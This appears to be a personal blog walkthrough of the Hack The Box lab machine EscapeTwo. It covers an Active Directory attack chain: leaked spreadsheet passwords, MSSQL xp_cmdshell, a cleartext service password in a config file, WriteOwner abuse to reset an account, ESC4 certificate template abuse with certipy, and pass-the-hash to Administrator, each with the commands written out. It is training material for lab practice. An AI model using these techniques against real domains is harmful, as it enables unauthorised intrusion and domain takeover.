---
title: "Hackthebox EscapeTwo Walkthrough"
description: "Hackthebox EscapeTwo Walkthrough"
date: 2026-12-20 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,EscapeTwo,Walkthrough,Windows]
image :
    path : /assets/img/escapetwo/banner.png
---

- EscapeTwo is a Windows Medium Level Machine and an Active Directory box . i start with assumed creds for rose , pull xlsx files from a readable share that leak the sql sa password , recover the sql_svc password from a setup ini , pivot through ryan , abuse WriteOwner and a certificate template ( ESC4 ) to forge an administrator certificate and own the domain .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- as is common with these AD boxes i started with credentials for rose / KxEPkKe6R8su . smbmap showed a readable Accounting Department share .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/escapetwo]
└─$ smbmap -H 10.129.3.24 -u rose -p KxEPkKe6R8su
	Accounting Department                             	READ ONLY
	Users                                             	READ ONLY
```

- i pulled two spreadsheets from it . accounts.xlsx held plaintext credentials , including the mssql sa account .

![](/assets/img/escapetwo/20260621212458.png)

```
| Username | Password         |
| -------- | ---------------- |
| angela   | 0fwz7Q4mSpurIt99 |
| oscar    | 86LxLBMgEWaKUnBG |
| kevin    | Md9Wlq1E5bZnVDVo |
| sa       | MSSQLP@ssw0rd!   |
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the sa account worked against mssql with Pwn3d , so i enabled xp_cmdshell and got command execution . digging through the filesystem i found the SQL server setup folder with a configuration ini that stores the sql_svc service account password in cleartext .

```
PS C:\SQL2019\ExpressAdv_ENU> type sql-Configuration.INI
SQLSVCACCOUNT="SEQUEL\sql_svc"
SQLSVCPASSWORD="WqSZAF6CysDQbGb3"
SAPWD="MSSQLP@ssw0rd!"
```

- that password was reused by ryan , who is in the remote management users group , so i winrm'd in as ryan and read the user flag .

```
┌──(kali㉿kali)-[~/…/escapetwo/ad]
└─$ evil-winrm -i 10.129.3.24 -u ryan -p 'WqSZAF6CysDQbGb3'
*Evil-WinRM* PS C:\Users\ryan\DEsktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- bloodhound showed ryan has WriteOwner over the ca_svc account . i took ownership , granted myself reset rights , and set a new password on ca_svc .

```
*Evil-WinRM* PS C:\Users\ryan\Documents> Set-DomainObjectOwner -Identity "ca_svc" -OwnerIdentity "ryan"
*Evil-WinRM* PS ...> Add-DomainObjectAcl -TargetIdentity "ca_svc" -Rights ResetPassword -PrincipalIdentity "ryan"
*Evil-WinRM* PS ...> Set-DomainUserPassword -Identity "ca_svc" -AccountPassword (ConvertTo-SecureString "Password123!!" -AsPlainText -Force)
```

- as ca_svc , certipy found the DunderMifflinAuthentication template vulnerable to ESC4 ( ca_svc can edit it ) . i rewrote the template to allow supplying a SAN , requested a cert for the administrator upn , and authenticated to pull the admin NT hash .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/escapetwo]
└─$ certipy-ad find -u 'ca_svc' -p 'Password123!!' -dc-ip 10.129.3.24 -vulnerable -enabled
    [!] Vulnerabilities
      ESC4                              : User has dangerous permissions.
```

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/escapetwo]
└─$ certipy-ad req -username ca_svc@sequel.htb -p 'Password123!!' -ca sequel-DC01-CA -template DunderMifflinAuthentication -target dc01.sequel.htb -upn administrator@sequel.htb
└─$ certipy auth -pfx administrator.pfx -domain sequel.htb
```

- that hash logged me in as administrator and gave me root .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/escapetwo]
└─$ evil-winrm -i 10.129.3.24 -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
